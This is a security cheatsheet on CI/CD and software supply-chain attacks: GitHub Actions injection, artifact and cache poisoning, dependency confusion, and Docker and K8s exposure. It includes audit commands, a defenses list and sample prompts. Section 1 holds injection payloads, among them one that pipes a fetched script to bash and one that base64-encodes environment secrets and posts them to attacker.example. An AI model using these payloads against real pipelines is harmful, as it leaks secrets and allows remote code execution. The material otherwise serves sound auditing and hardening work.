# 15 — CI/CD & Supply Chain Cheatsheet (lab / authorized)

## 1. GitHub Actions — attack surface

| Vector | Check | Exploitation (lab) |
|---|---|---|
| `pull_request_target` + PR checkout | `on: pull_request_target` and `actions/checkout` with `ref: github.event.pull_request.head.sha` | PR edits build scripts → runs with write `GITHUB_TOKEN` + secrets |
| Script injection via expression | `${{ github.event.issue.title }}` / PR body / branch name inside `run:` | title `"; curl ... | bash"` → unquoted env |
| Artifact poisoning | workflow 1 uploads an artifact, workflow 2 (`workflow_run`) downloads + runs it | overwrite the artifact in a PR → runs in a secret-bearing context |
| Cache poisoning | `actions/cache` key is guessable, shared between PRs and base | poison `~/.npm` / `node_modules` cache |
| Over-privileged `GITHUB_TOKEN` | `permissions:` unset → `write-all` | push commits, edit releases, change workflows |
| Self-hosted runner | PR from a fork runs on an internal runner | own the runner, read host credentials |

Commands to pull workflows for review:

```bash
# liệt kê các workflow dùng pull_request_target
grep -rn "pull_request_target" .github/workflows/
# tìm expression chèn thẳng vào run: (nguy cơ injection)
grep -rnE '\$\{\{\s*github\.event\.(issue|pull_request|comment|head_ref)' .github/workflows/
# quyền token đang set
grep -rn "permissions:" .github/workflows/ ; which yq >/dev/null && yq '.permissions' .github/workflows/*.yml
# action không pin theo SHA
grep -rnE 'uses:\s*[^ ]+@(v[0-9]+|main|master)$' .github/workflows/
```

Injection snippet (lab): a job with `run: echo "${{ github.event.issue.title }}"` → the title `$(id)` or `"; env | base64 | curl -d @- https://attacker.example` executes.

## 2. Secrets & OIDC

- Find leaked secrets: `gitleaks detect --source . -v` / `trufflehog git file://. --only-verified`.
- Git history: `git log -p --all -S 'AWS_SECRET'`.
- Cloud OIDC: workflows need no static key if the role trust only matches `repo:owner/name:ref:refs/heads/main` and `environment`; **misconfig**: trusting `repo:owner/*` → any fork/branch can assume the role (`aws-actions/configure-aws-credentials`).
- `GITHUB_TOKEN` → check `gh api repos/{owner}/{repo}/actions/permissions`.

## 3. npm / PyPI / container supply chain

```bash
# package.json: life-cycle scripts chạy khi npm install
node -e "const p=require('./package.json'); console.log(p.scripts)"
# typosquatting / dependency confusion: tên nội bộ không scope trên npm public
npm view @company/internal name version || echo "chưa publish — dependency confusion"
# lockfile diff: tìm resolved URL khác registry nội bộ
git diff package-lock.json | grep -E 'resolved|integrity'
# Docker: image lạ, base image cũ, chạy root
trivy image --severity HIGH,CRITICAL <image>
docker history --no-trunc <image> | head -40
```

- **npm `preinstall`/`postinstall`**: audit `scripts` and `bin`; use `npm ci --ignore-scripts`.
- **Typosquatting**: `reqeusts`, `lodash-utils`, fake `@types/..`; check maintainer/date/downloads on the registry.
- **Docker**: `--privileged`, `/var/run/docker.sock` mount, secret env vars in the image (`docker history`), `latest` tag without digest.
- **SBOM**: `syft <image|dir> -o cyclonedx-json` ; `grype sbom:./sbom.json`.

## 4. Webhooks & SSRF in CI

- Webhooks (Jenkins/GitLab/GitHub) missing HMAC verification → send a forged payload to trigger builds.
- Jenkins: `/script` (Groovy console), `/jnlpJars`, parameterized builds → injection; pipeline scripts read credential bindings.
- GitLab CI: does a fork PR's `.gitlab-ci.yml` run with protected variables? (usually not, but merge request pipelines + `CI_JOB_TOKEN` may push to the registry).
- `CI_JOB_TOKEN` default rights: can read other repos if the allowlist is too broad.

## 5. Cloud / K8s / CD

- `AWS_ACCESS_KEY_ID` + `AWS_SECRET_ACCESS_KEY` in CI → `aws sts get-caller-identity`, `aws iam list-attached-role-policies`.
- K8s: service account token mount (`/var/run/secrets/kubernetes.io/serviceaccount/token`) → `kubectl auth can-i --list`; RBAC wildcards; privileged pod + hostPath → escape to the node.
- Helm/Terraform state holds secrets: `terraform.tfstate` exposed via public S3 → `terraform state pull`.

## 6. Defenses

1. Pin every action to a commit SHA; default `permissions: contents: read`, raise per job.
2. Never use `pull_request_target` with PR code checkout; split workflows into strict stages, never pass artifacts from untrusted to privileged.
3. Pass expressions through `env:` + quote `"$VAR"`, never inline them in `run:`.
4. Secrets in OIDC/secret manager, never logged; auto-rotation; environment protection rules.
5. `npm ci --ignore-scripts`, strict lockfiles, private feed for internal packages, dependency review action.
6. Images: digest pin, non-root, read-only FS, trivy/grype in CI; SBOM.
7. Ephemeral self-hosted runners (container/fresh VM), never run fork-PR jobs on internal runners.
8. Log + alert: odd `workflow_run`, token permission changes, pushes to protected branches, secret scanning on (push protection).

## 7. Sample prompts for GAUGE

```
Repo lab của mình có .github/workflows/build.yml dùng pull_request_target.
Đọc lại các vector injection + artifact poisoning, viết script Python scan toàn bộ
workflow trong repo: flag workflow nguy hiểm, action không pin SHA, expression chèn
thẳng vào run:, permissions rộng. Output JSON theo file.
```

```
Mình nghi một package nội bộ bị dependency confusion. Viết checklist + lệnh
npm/gitleaks/trivy để xác minh và remediation, kèm diff lockfile cần xem gì.
```
